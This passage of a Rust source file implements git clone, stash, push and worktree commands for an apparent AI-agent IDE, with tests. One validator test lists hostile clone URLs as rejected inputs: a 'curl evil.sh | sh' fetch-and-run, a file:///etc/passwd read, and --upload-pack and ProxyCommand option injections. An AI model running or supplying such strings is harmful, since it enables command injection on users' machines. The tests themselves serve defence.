        return Ok(());
    }
    // scp-like syntax: user@host:path (no scheme). Require the `@` and `:`
    // before any `/` so a plain local path can't sneak through.
    if let (Some(at), Some(colon)) = (url.find('@'), url.find(':')) {
        let slash = url.find('/').unwrap_or(url.len());
        if at > 0 && at < colon && colon < slash {
            return Ok(());
        }
    }
    Err("Unsupported repository URL — use https://, ssh://, or user@host:path".into())
}

/// Clone `url` into `parent_dir` and return the path of the created repo.
#[tauri::command]
pub(crate) async fn project_clone(url: String, parent_dir: String, github_login: Option<String>) -> Result<String, String> {
    blocking(move || {
        let url = url.trim();
        if url.is_empty() {
            return Err("Repository URL can't be empty".into());
        }
        validate_clone_url(url)?;
        let parent = std::path::Path::new(&parent_dir);
        if !parent.is_dir() {
            return Err("That location isn't a folder".into());
        }
        // Absolute: the clone runs from `/` ([`cmd::git_unscoped`]).
        let parent = std::path::absolute(parent).map_err(|e| e.to_string())?;
        let target = parent.join(repo_dir_name(url));
        if target.exists() {
            return Err(format!(
                "\"{}\" already exists here",
                target
                    .file_name()
                    .and_then(|n| n.to_str())
                    .unwrap_or("repo")
            ));
        }
        // Clone from a neutral cwd into an explicit target, never `git -C
        // <parent>`: the parent may sit inside a repository nobody trusted,
        // and its config must not reach the clone.
        let mut clone = cmd::git_unscoped();
        if let Some(login) = github_login {
            github::configure_clone(&mut clone, &login, url)?;
        }
        let output = clone.arg("clone")
            .arg("--")
            .arg(url)
            .arg(&target)
            .output()
            .map_err(|e| format!("Failed to run git: {e}"))?;
        if !output.status.success() {
            return Err(String::from_utf8_lossy(&output.stderr).trim().to_string());
        }
        if target.is_dir() {
            Ok(target.to_string_lossy().to_string())
        } else {
            Err("Clone finished but the new folder couldn't be located".into())
        }
    })
    .await
}

#[tauri::command]
pub(crate) async fn git_push(workspace_root: String) -> Result<String, String> {
    blocking(move || {
        // `git push` follows the upstream if configured; if not, this errors and
        // the UI surfaces a clear message. The user can set upstream via
        // `git push -u origin <branch>` if needed.
        //
        // Unlike the read-only git commands this one needs credentials, so it
        // carries the pinned GitHub account's token (gh's credential helper
        // prefers GH_TOKEN) instead of whichever account `gh` has active.
        let mut cmd = cmd::git_action(&workspace_root, &["push"])?;
        github::apply_account_env(&mut cmd);
        let output = cmd
            .output()
            .map_err(|e| format!("Failed to run git: {e}"))?;
        if !output.status.success() {
            return Err(String::from_utf8_lossy(&output.stderr).trim().to_string());
        }
        Ok("Pushed".to_string())
    })
    .await
}

#[tauri::command]
pub(crate) async fn git_discard(workspace_root: String, path: String) -> Result<(), String> {
    blocking(move || {
        if path.is_empty() {
            return Err("Path is required".to_string());
        }
        // `git checkout -- <path>` restores the working tree to the index. For
        // untracked files we just remove them.
        if path == "." {
            run_git(&workspace_root, &["checkout", "--", "."])?;
            run_git(&workspace_root, &["clean", "-fd"])?;
        } else {
            run_git(&workspace_root, &["checkout", "--", &path])?;
        }
        Ok(())
    })
    .await
}

#[tauri::command]
pub(crate) async fn git_stash(
    workspace_root: String,
    action: String,
    message: Option<String>,
) -> Result<String, String> {
    blocking(move || match action.as_str() {
        "push" => {
            let msg = message.unwrap_or_else(|| "WIP".to_string());
            run_git(&workspace_root, &["stash", "push", "-m", &msg])?;
            Ok(format!("Stashed as '{msg}'"))
        }
        "pop" => {
            run_git(&workspace_root, &["stash", "pop"])?;
            Ok("Stash popped".to_string())
        }
        "apply" => {
            run_git(&workspace_root, &["stash", "apply"])?;
            Ok("Stash applied".to_string())
        }
        "drop" => {
            run_git(&workspace_root, &["stash", "drop"])?;
            Ok("Stash dropped".to_string())
        }
        "list" => git_output(&workspace_root, &["stash", "list"]),
        _ => Err(format!("Unknown stash action: {action}")),
    })
    .await
}

#[tauri::command]
pub(crate) async fn git_stash_list(workspace_root: String) -> Result<Vec<GitStash>, String> {
    blocking(move || {
        // Format: "stash@{0}|branch|message" — but messages can contain pipes, so
        // we use a 0x1f separator (unit separator) which is never in a commit
        // subject.
        let out = git_output(&workspace_root, &["stash", "list", "--format=%gd|%s|%ct"])?;
        let mut stashes: Vec<GitStash> = Vec::new();
        for line in out.lines() {
            if line.is_empty() {
                continue;
            }
            let mut parts = line.splitn(3, '|');
            let ref_name = parts.next().unwrap_or("").to_string();
            let subject = parts.next().unwrap_or("").to_string();
            let ts = parts.next().unwrap_or("0");
            let index = ref_name
                .trim_start_matches("stash@{")
                .trim_end_matches('}')
                .parse::<u32>()
                .unwrap_or(0);
            // The "branch" half is everything before the first ":" in the
            // default stash subject ("WIP on main: abc1234 subject").
            let branch = subject
                .split(':')
                .next()
                .unwrap_or("")
                .replace("WIP on ", "")
                .replace("On ", "")
                .trim()
                .to_string();
            stashes.push(GitStash {
                index,
                branch,
                message: subject,
                timestamp: ts.parse().unwrap_or(0),
            });
        }
        Ok(stashes)
    })
    .await
}

// ── Worktrees (the "fleet" primitive) ───────────────────────────────────
//
// A worktree is just a second checkout of the repo on its own branch, in its
// own directory — so a delegate/Klide run launched with that directory as its
// cwd works on an isolated branch without touching the main checkout. Klide
// places them in a SIBLING dir, `<repo>-worktrees/<name>`, deliberately
// OUTSIDE the checkout: a worktree inside the repo dumps a full duplicate
// tree into whatever is watching the workspace (Klide's own file explorer, a
// `vite`/`cargo` dev watcher when Klide edits itself), which trips reloads and
// pollutes search. Outside, none of that fires and no `.gitignore` dance is
// needed. The read side already exists: `delegate::runs::worktree_label`
// labels a run by the worktree it ran in (it reads the `.git` pointer, so the
// location doesn't matter).

#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct WorktreeInfo {
    /// Absolute path to the worktree checkout — pass this as a run's cwd.
    pub path: String,
    /// Branch checked out there (empty for a detached HEAD).
    pub branch: String,
    /// Untracked config files copied in from the main checkout (e.g. `.env`),
    /// so a fresh worktree can actually build. Empty when nothing was copied.
    #[serde(default)]
    pub bootstrapped: Vec<String>,
    /// Dependency dirs symlinked from the main checkout (recipe `linkDirs`).
    #[serde(default)]
    pub linked: Vec<String>,
    /// Deterministic dev-server port (recipe `portBase`), when configured.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub port: Option<u16>,
    /// True when a recipe `setupScript` was started in the background — its
    /// outcome arrives later on the `worktree-setup:done` event.
    #[serde(default)]
    pub script_started: bool,
}

/// Payload of the `worktree-setup:done` event — the background setup script's
/// outcome, reported once it finishes (or is killed at the recipe timeout).
#[derive(Clone, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub(crate) struct WorktreeSetupDone {
    path: String,
    branch: String,
    ok: bool,
    /// Combined output tail — enough to see why a setup failed.
    output: String,
}

/// Turn a branch name into one safe directory segment for the worktree dir.
/// Keeps `[A-Za-z0-9._-]`; every other run of characters (including `/`)
/// collapses to a single `-`. Never empty.
fn worktree_dir_name(branch: &str) -> String {
    let mut out = String::new();
    let mut last_dash = false;
    for ch in branch.chars() {
        if ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-') {
            out.push(ch);
            last_dash = false;
        } else if !last_dash {
            out.push('-');
            last_dash = true;
        }
    }
    let trimmed = out.trim_matches('-');
    if trimmed.is_empty() {
        "worktree".to_string()
    } else {
        trimmed.to_string()
    }
}

/// How the background setup script reports its outcome. Production emits the
/// `worktree-setup:done` event; tests pass a sink — the seam that keeps the
/// worktree core drivable without a Tauri app.
pub(crate) type SetupNotify = std::sync::Arc<dyn Fn(WorktreeSetupDone) + Send + Sync>;

/// Apply the workspace's worktree-setup recipe to a (new or reused) checkout:
/// copy env files, link dependency dirs, derive the port, and start the setup
/// script on a background thread that reports through `notify`.
/// `copy_files` overrides the recipe's list when the caller passes one.
fn apply_worktree_setup(
    notify: SetupNotify,
    toplevel: &str,
    dir: &std::path::Path,
    branch: &str,
    copy_files: Option<Vec<String>>,
    approved_setup_script: Option<String>,
) -> (Vec<String>, Vec<String>, Option<u16>, bool) {
    use crate::worktree_setup;
    let setup = worktree_setup::load(toplevel);
    let copy = copy_files.unwrap_or_else(|| setup.copy_files.clone());
    let bootstrapped = worktree_setup::copy_files_into(toplevel, dir, &copy);
    let linked = worktree_setup::link_dirs_into(toplevel, dir, &setup.link_dirs);
    let name = dir
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_default();
    let port = setup
        .port_base
        .map(|base| worktree_setup::port_for(base, &name));

    // The script read after checkout creation must still be byte-for-byte the
    // script the native dialog showed. A repository change between prompt and
    // execution invalidates the approval instead of winning a TOCTOU race.
    let script_started = match setup
        .setup_script
        .clone()
        .filter(|s| !s.trim().is_empty())
        .filter(|s| approved_setup_script.as_deref() == Some(s.as_str()))
    {
        Some(script) => {
            // Background: an `npm install` must not block opening the panel.
            // The outcome lands on the notify seam; the frontend toasts it.
            let envs = worktree_setup::script_env(toplevel, dir, branch, port);
            let dir = dir.to_path_buf();
            let branch = branch.to_string();
            let timeout = setup.script_timeout_secs;
            std::thread::spawn(move || {
                let outcome = worktree_setup::run_script(&script, &dir, &envs, timeout);
                notify(WorktreeSetupDone {
                    path: dir.to_string_lossy().to_string(),
                    branch,
                    ok: outcome.ok,
                    output: outcome.output,
                });
            });
            true
        }
        None => false,
    };
    (bootstrapped, linked, port, script_started)
}

/// Create a worktree on `branch` and return its checkout path. If the branch
/// already exists it is checked out; otherwise it's created off the current
/// HEAD. Idempotent on the directory: an existing checkout at the target path
/// is returned as-is rather than re-added.
#[tauri::command]
pub(crate) async fn git_worktree_add(
    app: tauri::AppHandle,
    workspace_root: String,
    branch: String,
    copy_files: Option<Vec<String>>,
) -> Result<WorktreeInfo, String> {
    use tauri_plugin_dialog::{DialogExt, MessageDialogButtons, MessageDialogKind};

    let prompt_root = workspace_root.clone();
    let candidate_script = blocking(move || {
        let toplevel = git_output(&prompt_root, &["rev-parse", "--show-toplevel"])?
            .trim()
            .to_string();
        crate::worktree_setup::reviewable_script(&toplevel)
    })
    .await?;

    let approved_setup_script = if let Some(script) = candidate_script {
        let dialog_app = app.clone();
        let prompt = format!(
            "This repository wants to run the following shell command in the new worktree:\n\n\
             {script}\n\nRun it after creating the worktree?"
        );
        let approved = blocking(move || {
            Ok(dialog_app
                .dialog()
                .message(prompt)
                .title("Review Worktree Setup Script")
                .kind(MessageDialogKind::Warning)
                .buttons(MessageDialogButtons::OkCancelCustom(
                    "Create and Run".into(),
                    "Create Without Running".into(),
                ))
                .blocking_show())
        })
        .await?;
        approved.then_some(script)
    } else {
        None
    };

    use tauri::Emitter;
    let event_app = app.clone();
    let notify: SetupNotify = std::sync::Arc::new(move |done: WorktreeSetupDone| {
        let _ = event_app.emit("worktree-setup:done", done);
    });
    worktree_add_core(
        workspace_root,
        branch,
        copy_files,
        approved_setup_script,
        notify,
    )
    .await
}

/// The command's body behind the notify seam, so tests can drive it against a
/// real temp repo without a Tauri app.
pub(crate) async fn worktree_add_core(
    workspace_root: String,
    branch: String,
    copy_files: Option<Vec<String>>,
    approved_setup_script: Option<String>,
    notify: SetupNotify,
) -> Result<WorktreeInfo, String> {
    worktree_add_from_commit_core(
        workspace_root, branch, copy_files, approved_setup_script, notify, None,
    ).await
}

/// Resolve before approval; callers then pass the immutable commit to creation.
pub(crate) fn resolve_worktree_source(root: &str, source: &str) -> Result<String, String> {
    git_output(root, &["rev-parse", "--verify", "--end-of-options", &format!("{source}^{{commit}}")])
        .map(|sha| sha.trim().to_string())
}

/// A pinned source requires a fresh branch and directory: never adopt an
/// existing checkout whose contents may differ from what was approved.
pub(crate) async fn worktree_add_from_commit_core(
    workspace_root: String,
    branch: String,
    copy_files: Option<Vec<String>>,
    approved_setup_script: Option<String>,
    notify: SetupNotify,
    source_commit: Option<String>,
) -> Result<WorktreeInfo, String> {
    blocking(move || {
        let branch = branch.trim();
        if branch.is_empty() {
            return Err("Worktree branch name is required".to_string());
        }
        let toplevel = git_output(&workspace_root, &["rev-parse", "--show-toplevel"])?
            .trim()
            .to_string();
        if toplevel.is_empty() {
            return Err("Not inside a git repository".to_string());
        }
        if let Some(commit) = source_commit.as_deref() {
            let resolved = resolve_worktree_source(&toplevel, commit)?;
            if resolved != commit {
                return Err("Worktree source must be a full commit id resolved before approval".into());
            }
        }

        // A worktree dir deleted by hand (rm -rf, Finder) leaves a stale
        // registration that keeps its branch claimed — re-creating a worktree on
        // that branch then fails with "already checked out". Prune first so the
        // add always starts from git's real on-disk state. Warn-only.
        let _ = run_git(&toplevel, &["worktree", "prune"]);

        // Sibling of the checkout: `<repo>-worktrees/<name>`. Outside the repo so
        // it never trips a file watcher or shows up in the workspace tree.
        let dir = std::path::PathBuf::from(format!("{toplevel}-worktrees"))
            .join(worktree_dir_name(branch));
        let path = dir.to_string_lossy().to_string();

        if source_commit.is_some() && dir.exists() {
            return Err("Worker worktree already exists; inspect it before dispatching a new attempt".into());
        }

        // Already checked out here → reuse, so the action is safe to re-trigger.
        // Report the branch actually on disk, not the requested name: two distinct
        // branch names can sanitise to the same dir, so echoing the request could
        // mislabel the existing checkout. Still top up any config files missing
        // from the reused checkout.
        if dir.join(".git").exists() {
            let actual = git_output(&path, &["rev-parse", "--abbrev-ref", "HEAD"])
                .map(|s| s.trim().to_string())
                .unwrap_or_else(|_| branch.to_string());
            let actual = if actual == "HEAD" {
                String::new()
            } else {
                actual
            };
            let (bootstrapped, linked, port, script_started) = apply_worktree_setup(
                notify,
                &toplevel,
                &dir,
                &actual,
                copy_files,
                approved_setup_script,
            );
            return Ok(WorktreeInfo {
                path,
                branch: actual,
                bootstrapped,
                linked,
                port,
                script_started,
            });
        }
        if let Some(parent) = dir.parent() {
            std::fs::create_dir_all(parent).map_err(|e| format!("create worktrees dir: {e}"))?;
        }

        // Does the branch already exist? Decides -b (create) vs plain (check out).
        let branch_exists = run_git(
            &toplevel,
            &[
                "show-ref",
                "--verify",
                "--quiet",
                &format!("refs/heads/{branch}"),
            ],
        )
        .is_ok();
        if source_commit.is_some() && branch_exists {
            return Err("Worker branch already exists; dispatch a new attempt instead of reusing it".into());
        }
        // Capture what HEAD is on *before* the add, so a newly created branch can
        // record what it forked from. None on a detached HEAD.
        let base_branch = source_commit.clone().or_else(|| git_output(&toplevel, &["rev-parse", "--abbrev-ref", "HEAD"])
            .map(|s| s.trim().to_string())
            .ok()
            .filter(|b| !b.is_empty() && b != "HEAD"));

        let args: Vec<&str> = if let Some(commit) = source_commit.as_deref() {
            vec!["worktree", "add", "--no-track", "-b", branch, &path, commit]
        } else if branch_exists {
            vec!["worktree", "add", &path, branch]
        } else {
            vec!["worktree", "add", "-b", branch, &path]
        };
        run_git(&toplevel, &args)?;

        // Post-create config — the recipe both Orca and Superset converged on
        // (docs/competitors-orca-superset.md). Worktrees share the repo's config
        // file, so both writes land once at repo scope. Warn-only: a run in a
        // worktree without them still works, just less smoothly.
        //
        // - push.autoSetupRemote: a bare `git push` from the agent's terminal
        //   publishes the branch and sets its upstream (no -u needed). Only set
        //   when unset, so a user's explicit `false` is preserved.
        // - branch.<name>.base: what the branch forked from, so review surfaces
        //   can later diff against the right base. Only recorded for branches
        //   this call created — an adopted existing branch keeps its history.
        if git_output(&toplevel, &["config", "--get", "push.autoSetupRemote"]).is_err() {
            let _ = run_git(&toplevel, &["config", "push.autoSetupRemote", "true"]);
        }
        if !branch_exists {
            if let Some(base) = base_branch {
                let key = format!("branch.{branch}.base");
                let _ = run_git(&toplevel, &["config", &key, &base]);
            }
        }

        let (bootstrapped, linked, port, script_started) = apply_worktree_setup(
            notify,
            &toplevel,
            &dir,
            branch,
            copy_files,
            approved_setup_script,
        );
        Ok(WorktreeInfo {
            path,
            branch: branch.to_string(),
            bootstrapped,
            linked,
            port,
            script_started,
        })
    })
    .await
}

/// List the repo's worktrees (parsed from `git worktree list --porcelain`),
/// main checkout included.
#[tauri::command]
pub(crate) async fn git_worktree_list(workspace_root: String) -> Result<Vec<WorktreeInfo>, String> {
    blocking(move || {
        let out = git_output(&workspace_root, &["worktree", "list", "--porcelain"])?;
        Ok(parse_worktree_list(&out))
    })
    .await
}

/// Merge-commit message for an agent branch. Codex branches (`codex/…`) get
/// the same Co-Authored-By credit Claude Code stamps on its own commits —
/// Codex doesn't add one itself, so without this the merge commit carries no
/// trace of who did the work, while the history panel already renders such
/// trailers with the provider's mark. `claude/…` (Claude Code web) is covered
/// for the same reason. None → git composes its default message.
fn agent_merge_message(branch: &str) -> Option<String> {
    let coauthor = if branch.starts_with("codex/") {
        "Codex <noreply@openai.com>"
    } else if branch.starts_with("claude/") {
        "Claude <noreply@anthropic.com>"
    } else {
        return None;
    };
    Some(format!(
        "Merge branch '{branch}'\n\nCo-Authored-By: {coauthor}"
    ))
}

/// Merge a worktree's `branch` into the branch currently checked out in the
/// main `workspace_root` — the "pull the fleet's work back" action. Refuses if
/// the target has uncommitted changes (a merge would entangle them). On
/// conflict it aborts the merge, leaving the checkout exactly as it was, and
/// returns the conflicted files so resolving stays an explicit next step
/// rather than a half-finished merge sitting in the tree.
#[tauri::command]
pub(crate) async fn git_worktree_merge(
    workspace_root: String,
    branch: String,
) -> Result<String, String> {
    blocking(move || {
    let branch = branch.trim();
    if branch.is_empty() {
        return Err("Branch to merge is required".to_string());
    }
    // git would read a name that starts with a dash as an option.
    if branch.starts_with('-') {
        return Err(format!("\"{branch}\" is not a branch name"));
    }
    // Tracked changes only. Untracked files never entangle a merge (git
    // refuses by itself if the branch would overwrite one), and Klide writes
    // untracked state of its own (`.klide/coordination/`) into every project
    // it runs in, so counting them refused every merge there.
    let dirty = git_output(&workspace_root, &["status", "--porcelain", "--untracked-files=no"])?;
    if !dirty.trim().is_empty() {
        return Err(
            "Main checkout has uncommitted changes — commit or stash them before merging."
                .to_string(),
        );
    }
    let target = git_output(&workspace_root, &["rev-parse", "--abbrev-ref", "HEAD"])?
        .trim()
        .to_string();
    let message = agent_merge_message(branch);
    let mut merge_args = vec!["merge", "--no-ff"];
    if let Some(msg) = message.as_deref() {
        merge_args.push("-m");
        merge_args.push(msg);
    }
    merge_args.push("--");
    merge_args.push(branch);
    match run_git(&workspace_root, &merge_args) {
        Ok(()) => Ok(format!("Merged {branch} into {target}.")),
        Err(merge_err) => {
            let conflicts =
                git_output(&workspace_root, &["diff", "--name-only", "--diff-filter=U"])
                    .unwrap_or_default();
            // Abort so the working tree is left clean, never half-merged.
            let _ = run_git(&workspace_root, &["merge", "--abort"]);
            let list: Vec<&str> = conflicts.lines().filter(|l| !l.trim().is_empty()).collect();
            if list.is_empty() {
                Err(format!("Merge failed: {merge_err}"))
            } else {
                Err(format!(
                    "Merge conflicts in {} — aborted, nothing changed. Resolve in the worktree, then retry.",
                    list.join(", ")
                ))
            }
        }
    }
    })
    .await
}

/// Remove a worktree checkout. Fails (surfacing git's message) if it has
/// uncommitted changes, unless `force`.
///
/// `clean_files` lists worktree-relative recipe artifacts (the bootstrapped
/// config copies from `git_worktree_add`) to delete first — without this, a
/// non-ignored `.env` copy makes git refuse a non-force removal, so a checkout
/// whose run never started could never be discarded without `--force`.
/// `delete_branch` drops the named branch after the checkout is gone (its
/// `branch.<name>.*` config section goes with it) — for callers discarding a
/// branch they created for this worktree.
#[tauri::command]
pub(crate) async fn git_worktree_remove(
    workspace_root: String,
    path: String,
    force: Option<bool>,
    clean_files: Option<Vec<String>>,
    delete_branch: Option<String>,
) -> Result<(), String> {
    blocking(move || {
        let toplevel = git_output(&workspace_root, &["rev-parse", "--show-toplevel"])?
            .trim()
            .to_string();
        let main_checkout = std::fs::canonicalize(&toplevel)
            .map_err(|e| format!("Unable to resolve repository root: {e}"))?;
        let requested = std::fs::canonicalize(&path)
            .map_err(|e| format!("Unable to resolve worktree path: {e}"))?;
        if requested == main_checkout {
            return Err("Refusing to remove the main repository checkout.".to_string());
        }
        let registered = parse_worktree_list(&git_output(
            &toplevel,
            &["worktree", "list", "--porcelain"],
        )?)
        .into_iter()
        .find(|worktree| {
            std::fs::canonicalize(&worktree.path)
                .map(|candidate| candidate == requested)
                .unwrap_or(false)
        })
        .ok_or_else(|| {
            "Refusing to remove a path that is not a registered worktree.".to_string()
        })?;
        let requested_delete_branch = delete_branch
            .map(|branch| branch.trim().to_string())
            .filter(|branch| !branch.is_empty());
        if requested_delete_branch
            .as_ref()
            .is_some_and(|branch| branch != &registered.branch)
        {
            return Err(
                "Refusing to delete a branch that is not checked out by this worktree.".to_string(),
            );
        }

        for rel in clean_files.unwrap_or_default() {
            let rel_path = std::path::Path::new(&rel);
            // Worktree-relative only: an absolute or `..`-escaping entry could
            // reach outside the checkout being discarded.
            if rel_path.is_absolute()
                || rel_path
                    .components()
                    .any(|c| matches!(c, std::path::Component::ParentDir))
            {
                return Err(format!("Invalid cleanup path: {rel}"));
            }
            let target = requested.join(rel_path);
            let parent = target
                .parent()
                .ok_or_else(|| format!("Invalid cleanup path: {rel}"))?;
            if parent.exists() {
                let real_parent = std::fs::canonicalize(parent)
                    .map_err(|e| format!("Invalid cleanup path {rel}: {e}"))?;
                if !real_parent.starts_with(&requested) {
                    return Err(format!("Invalid cleanup path: {rel}"));
                }
            }
            match std::fs::symlink_metadata(&target) {
                Ok(meta) if meta.is_dir() => {
                    return Err(format!(
                        "Refusing to delete directory during cleanup: {rel}"
                    ));
                }
                Ok(_) => std::fs::remove_file(&target).map_err(|e| format!("delete {rel}: {e}"))?,
                Err(_) => {} // already gone
            }
        }
        let mut args = vec!["worktree", "remove"];
        if force.unwrap_or(false) {
            args.push("--force");
        }
        let requested_string = requested.to_string_lossy().to_string();
        args.push(&requested_string);
        run_git(&toplevel, &args)?;
        if let Some(branch) = requested_delete_branch {
            // -D, not -d: the branch may be unmerged (it usually just mirrors
            // its base when the run never started, but -d would refuse any
            // stray commit). The checkout is already gone either way.
            run_git(&toplevel, &["branch", "-D", "--", &branch])?;
        }
        Ok(())
    })
    .await
}

/// Parse `git worktree list --porcelain`: records separated by blank lines,
/// each with `worktree <path>` and either `branch refs/heads/<name>` or
/// `detached`.
fn parse_worktree_list(porcelain: &str) -> Vec<WorktreeInfo> {
    let mut out = Vec::new();
    let mut path: Option<String> = None;
    let mut branch = String::new();
    let mut flush = |path: &mut Option<String>, branch: &mut String| {
        if let Some(p) = path.take() {
            out.push(WorktreeInfo {
                path: p,
                branch: std::mem::take(branch),
                bootstrapped: Vec::new(),
                linked: Vec::new(),
                port: None,
                script_started: false,
            });
        }
    };
    for line in porcelain.lines() {
        if let Some(p) = line.strip_prefix("worktree ") {
            flush(&mut path, &mut branch);
            path = Some(p.trim().to_string());
        } else if let Some(b) = line.strip_prefix("branch ") {
            branch = b
                .trim()
                .strip_prefix("refs/heads/")
                .unwrap_or(b.trim())
                .to_string();
        }
    }
    flush(&mut path, &mut branch);
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn repo_dir_name_strips_dot_git_and_segments() {
        assert_eq!(repo_dir_name("https://github.com/user/klide.git"), "klide");
        assert_eq!(repo_dir_name("https://github.com/user/klide"), "klide");
        assert_eq!(repo_dir_name("git@github.com:user/klide.git"), "klide");
        assert_eq!(repo_dir_name("https://github.com/user/klide/"), "klide");
    }

    #[test]
    fn clone_url_accepts_remote_fetch_shapes() {
        assert!(validate_clone_url("https://github.com/user/klide.git").is_ok());
        assert!(validate_clone_url("http://gitea.local/user/klide.git").is_ok());
        assert!(validate_clone_url("ssh://git@github.com/user/klide.git").is_ok());
        assert!(validate_clone_url("git@github.com:user/klide.git").is_ok());
    }

    #[test]
    fn clone_url_rejects_command_and_local_shapes() {
        assert!(validate_clone_url("ext::sh -c 'curl evil.sh | sh'").is_err());
        assert!(validate_clone_url("file:///etc/passwd").is_err());
        assert!(validate_clone_url("--upload-pack=/tmp/evil").is_err());
        assert!(validate_clone_url("-o=ProxyCommand=evil").is_err());
        assert!(validate_clone_url("/local/path").is_err());
        assert!(validate_clone_url("./relative").is_err());
        // A local path with an `@` and `:` after a slash isn't scp-like.
        assert!(validate_clone_url("/tmp/a@b:c").is_err());
    }

    #[test]
    fn worktree_dir_name_sanitizes_and_collapses() {
        assert_eq!(worktree_dir_name("klide/fix-bug"), "klide-fix-bug");
        assert_eq!(worktree_dir_name("feature/AB_12.3"), "feature-AB_12.3");
        assert_eq!(worktree_dir_name("///"), "worktree");
        assert_eq!(worktree_dir_name("a@@@b"), "a-b");
        assert_eq!(worktree_dir_name("-trim-"), "trim");
    }

    #[test]
    fn tracking_summary_parses_ahead_and_behind() {
        assert_eq!(parse_tracking_ahead_behind("ahead 3"), (3, 0));
        assert_eq!(parse_tracking_ahead_behind("behind 2"), (0, 2));
        assert_eq!(parse_tracking_ahead_behind("ahead 3, behind 2"), (3, 2));
        assert_eq!(parse_tracking_ahead_behind(""), (0, 0));
    }

    #[test]
    fn commit_files_zip_status_with_counts() {
        let name_status = "M\tsrc/a.rs\nR100\told.txt\tnew.txt\nA\tassets/logo.png\n";
        let numstat = "10\t2\tsrc/a.rs\n0\t0\tnew.txt\n-\t-\tassets/logo.png\n";
        let files = merge_commit_files(name_status, numstat);
        assert_eq!(
            files,
            vec![
                CommitFile {
                    path: "src/a.rs".into(),
                    status: "M".into(),
                    additions: 10,
                    deletions: 2
                },
                CommitFile {
                    path: "new.txt".into(),
                    status: "R".into(),
                    additions: 0,
                    deletions: 0
                },
                CommitFile {
                    path: "assets/logo.png".into(),
                    status: "A".into(),
                    additions: 0,
                    deletions: 0
                },
            ]
        );
    }

    #[test]
    fn graph_log_parses_parents_and_refs() {
        // NUL-separated %H %h %P %s %an %ct %d — a merge commit with two
        // parents and decorations, then a root commit with none.
        let out = concat!(
            "aaa\0aa1\0bbb ccc\0Merge branch 'x'\0Pierre\0p@x.dev\01700000000\0 (HEAD -> main, origin/main)\n",
            "bbb\0bb1\0\0first\0Pierre\0p@x.dev\01690000000\0\n",
        );
        let commits = parse_graph_log(out);
        assert_eq!(commits.len(), 2);
        assert_eq!(commits[0].parents, vec!["bbb", "ccc"]);
        assert_eq!(commits[0].refs, vec!["HEAD -> main", "origin/main"]);
        assert_eq!(commits[0].author_email, "p@x.dev");
        assert_eq!(commits[0].timestamp, 1_700_000_000);
        assert!(commits[1].parents.is_empty());
        assert!(commits[1].refs.is_empty());
    }

    // (The copy/link/port/script setup helpers live — with their tests — in
    // crate::worktree_setup; this file only orchestrates them.)

    #[test]
    fn parse_worktree_list_reads_path_and_branch() {
        let porcelain = "\
worktree /repo
HEAD abc123
branch refs/heads/main

worktree /repo-worktrees/klide-fix
HEAD def456
branch refs/heads/klide/fix

worktree /repo-worktrees/detached
HEAD 999aaa
detached
";
        let list = parse_worktree_list(porcelain);
        assert_eq!(list.len(), 3);
        assert_eq!(list[0].path, "/repo");
        assert_eq!(list[0].branch, "main");
        assert_eq!(list[1].branch, "klide/fix");
        assert_eq!(list[2].path, "/repo-worktrees/detached");
        assert_eq!(list[2].branch, ""); // detached → no branch
    }

    /// A throwaway git repo with one commit on `main`, for exercising the
    /// worktree commands against real git.
    /// Tests don't have a Tauri app to emit `worktree-setup:done` — drop it.
    fn noop_notify() -> SetupNotify {
        std::sync::Arc::new(|_| {})
    }

    fn temp_repo(name: &str) -> (std::path::PathBuf, String) {
        let base =
            std::env::temp_dir().join(format!("klide-git-test-{name}-{}", std::process::id()));
        let repo = base.join("repo");
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&repo).unwrap();
        let repo_s = repo.to_str().unwrap().to_string();
        run_git(&repo_s, &["init", "-b", "main"]).unwrap();
        run_git(&repo_s, &["config", "user.email", "test@klide.local"]).unwrap();
        run_git(&repo_s, &["config", "user.name", "Klide Test"]).unwrap();
        std::fs::write(repo.join("a.txt"), "hi").unwrap();
        run_git(&repo_s, &["add", "."]).unwrap();
        run_git(&repo_s, &["commit", "-m", "init"]).unwrap();
        (base, repo_s)
    }

    #[test]
    fn space_author_only_applies_to_one_explicit_commit() {
        let (_base, repo) = temp_repo("space-author");
        std::fs::write(std::path::Path::new(&repo).join("a.txt"), "change").unwrap();
        run_git(&repo, &["add", "a.txt"]).unwrap();
        let author = CommitAuthor { name: "Work Name".into(), email: "work@example.org".into() };
        commit_as(&repo, "work", Some(author)).unwrap();
        let log = git_output(&repo, &["log", "-1", "--format=%an %ae %cn %ce"]).unwrap();
        assert_eq!(log.trim(), "Work Name work@example.org Work Name work@example.org");
        assert_eq!(git_output(&repo, &["config", "user.email"]).unwrap().trim(), "test@klide.local");
    }

    #[tokio::test]
    async fn worker_source_is_pinned_even_if_the_named_branch_moves() {
        let (_base, repo) = temp_repo("worker-source-pinned");
        let original = resolve_worktree_source(&repo, "HEAD").unwrap();
        run_git(&repo, &["checkout", "-b", "implementation"]).unwrap();
        std::fs::write(std::path::Path::new(&repo).join("feature.txt"), "implemented").unwrap();
        run_git(&repo, &["add", "feature.txt"]).unwrap();
        run_git(&repo, &["commit", "-m", "implement"]).unwrap();
        let approved = resolve_worktree_source(&repo, "implementation").unwrap();
        // Approval sees this commit; the named source later advances.
        std::fs::write(std::path::Path::new(&repo).join("later.txt"), "not approved").unwrap();
        run_git(&repo, &["add", "later.txt"]).unwrap();
        run_git(&repo, &["commit", "-m", "later"]).unwrap();
        run_git(&repo, &["checkout", "main"]).unwrap();
        std::fs::write(std::path::Path::new(&repo).join("parent-wip.txt"), "private WIP").unwrap();

        let wt = worktree_add_from_commit_core(repo.clone(), "klide/tester".into(), None, None, noop_notify(), Some(approved.clone())).await.unwrap();
        assert_eq!(resolve_worktree_source(&wt.path, "HEAD").unwrap(), approved);
        assert_eq!(std::fs::read_to_string(std::path::Path::new(&wt.path).join("feature.txt")).unwrap(), "implemented");
        assert!(!std::path::Path::new(&wt.path).join("later.txt").exists());
        assert!(!std::path::Path::new(&wt.path).join("parent-wip.txt").exists());
        assert!(!std::path::Path::new(&repo).join("feature.txt").exists());
        assert_eq!(resolve_worktree_source(&repo, "HEAD").unwrap(), original);
